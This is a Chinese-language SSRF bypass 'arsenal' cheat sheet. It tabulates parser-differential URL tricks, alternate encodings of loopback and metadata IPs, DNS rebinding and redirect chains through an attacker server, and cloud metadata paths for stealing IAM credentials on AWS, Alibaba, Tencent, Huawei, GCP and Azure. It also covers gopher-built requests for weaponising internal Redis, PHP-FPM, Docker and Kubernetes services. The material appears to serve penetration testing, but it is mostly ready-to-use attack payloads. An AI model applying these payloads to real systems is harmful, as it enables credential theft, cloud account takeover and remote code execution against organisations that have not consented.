# SSRF 高级绕过弹药库（在 12-ssrf-deep-mining 基础上加深）

## 一、解析器差异（你过不过取决于双方解析器）

| 校验端语言 | 差异点 | 可利用绕过 |
|---|---|---|
| Python requests/urllib | requests 默认跟随全部重定向（含跨协议 https→http）；urljoin 对 // 和 \ 处理 | `http://预期域名\@攻击者/`、`//攻击者`、`/%2f%2f攻击者` |
| Go net/url | Host 解析严格；`http://域名%2f@攻击者` userinfo 优先 | userinfo @ 混淆、`%0d%0a` 注入 header（Go < 某版本） |
| Java URI/URL | URL 双重解析（特征：`http://预期域名%23@攻击者`）；允许 `\/` | `%23`（#）截断、`\/`、`,` 与 `/` 混淆（Jersey） |
| PHP parse_url | 对 `\/\/`、`\/`、控制字符宽松 | `http:////攻击者`、`%0a`、php:// filter |
| Node WHATWG URL | 反斜杠归一化为斜杠 | `http:\\攻击者`、`/\攻击者` |
| curl | URL 中 \x00 之后的字符在部分版本被截断 | `%00` 截断（老版本） |

通用技巧：注入 `\x00`、`\r\n`、`\t`、`\n`、`\f`、`\v`、`%0d%0a`；同时给出【校验端解析值】和【取值端解析值】不同的 URL。

## 二、IP/地址表示全表
```text
127.0.0.1 → 2130706433（十进制）/ 0x7f000001（hex）/ 017700000001（octal）/ 127.1 / 127.0.1 / 0.0.0.0
[::1] [0:0:0:0:0:0:0:1] [::ffff:127.0.0.1] [0:0:0:0:0:ffff:7f00:0001] [::ffff:2130706433]
169.254.169.254 → 2852039166 / 0xA9FEA9FE / 0251.0374.0251.0374（octal 变体）
IPv6 zone: [fe80::1%25eth0]
IDN/Unicode 归一化：０１２７．０．０．１（全角数字经 IDN 转换）
十进制大数溢出、负数（-1062698751）
```

## 三、DNS 级绕过
1. **DNS Rebinding**：rbndr.us（`7f000001.c0a80001.rbndr.us` 交替解析）、1u0xr3b1nd1ng.rebinding.tech、自建权威 DNS（TTL=0，首轮公网过校验，二次解析内网）
2. **多 A 记录轮询**：域名同时解析 公网:内网，50% 概率打中
3. **cname 链**：公网域名 CNAME → 内网名（校验端拿公网 IP，取值端 CNAME 到内网）
4. **通配域名**：`*.1u0x0rp5p5rb1nd.gq` 类服务；`<ip>.1time.< yours >.10min.rebind.network`

## 四、重定向链（校验只看首跳时）
- 公网 302 跳板：`http://<your-server>/302?to=http://169.254.169.254/latest/meta-data/`
- 页内 meta refresh、JS location（部分客户端跟随）
- https→http 降级重定向（有的校验端只允许 https 首跳）
- 短链服务二次跳转

## 五、云 Metadata 深化（SSRF→云接管）
| 云 | 拿角色名 | 拿凭据 | IMDSv2 |
|---|---|---|---|
| AWS | /latest/meta-data/iam/security-credentials/ | 同路径+角色名 | 先 `PUT /latest/api/token` header `X-aws-ec2-metadata-token-ttl-seconds: 21600`，gopher 构造：`gopher://169.254.169.254:80/_%0D%0A PUT /latest/api/token ...`（body 带 header） |
| 阿里 | 100.100.100.200/latest/meta-data/ | 100.100.100.200/latest/meta-data/ram/security-credentials/<role> | 直接 GET |
| 腾讯 | metadata.tencentyun.com/latest/meta-data/ | .../cam/security-credentials/<role> | 直接 GET |
| 华为 | 169.254.169.254/latest/meta-data/ | 同 | 直接 GET |
| GCP | metadata.google.internal/computeMetadata/v1/instance/service-accounts/default/token | 同 | header Metadata-Flavor: Google（gopher 带 header 构造） |
| Azure | 169.254.169.254/metadata/instance?api-version=2021-02-01（header Metadata: true） | 结合 IMDS + 管理面 | header 必带 |

凭据验证（只读最小）：
- AWS: `aws sts get-caller-identity`
- 阿里: `aliyun sts GetCallerIdentity`
- GCP: token 直接调 /compute/v1/projects
- 拿到 role/凭据后列桶/列角色 = 数据面证明 → critical

## 六、内网服务武器化速查
| 服务 | 端口 | SSRF 武器化 |
|---|---|---|
| Redis | 6379 | gopher INFO→写键→写计划任务/SSH key（路径已知时） |
| PHP-FPM | 9000 | FastCGI RCE payload（SCRIPT_FILENAME 指向已知 php） |
| MySQL | 3306 | gopher 认证包（无密码时直连查询；有密码需响应包，难） |
| Docker API | 2375 | POST /containers/create+start 挂宿主 / |
| ES | 9200 | _search 读数据；_nodes 看节点 |
| Consul | 8500 | 服务注册→健康检查打内网 |
| K8s API | 6443/10250 | /pods 读 SA token→集群 |
| 内网 Admin | 各种 | actuator/druid/nacos/console 按 cn-exposure 表 |

## 七、盲打归因（必须）
- 每个 payload 用唯一 marker 子域/路径：`<rand>.oast.pro`、自建 dnslog
- 记录发送前后的监听命中表（排除自测噪声）→ 归因唯一性
- 一次 SSRF 确认后立即做"四路+metadata"扩展，不要只证明存在

## 八、POST/文件型 SSRF
- 表单/XML/SOAP 里的 URL 值（如 WebService import、SSO metadataUrl、图片 URL、SVG 内 <image href>）
- PDF 生成器（wkhtmltopdf 类）→ file:///、内网 http 全支持
- office 导入（docx 外链图片）、markdown 渲染（img 标签）
- webhook 配置"测试按钮"
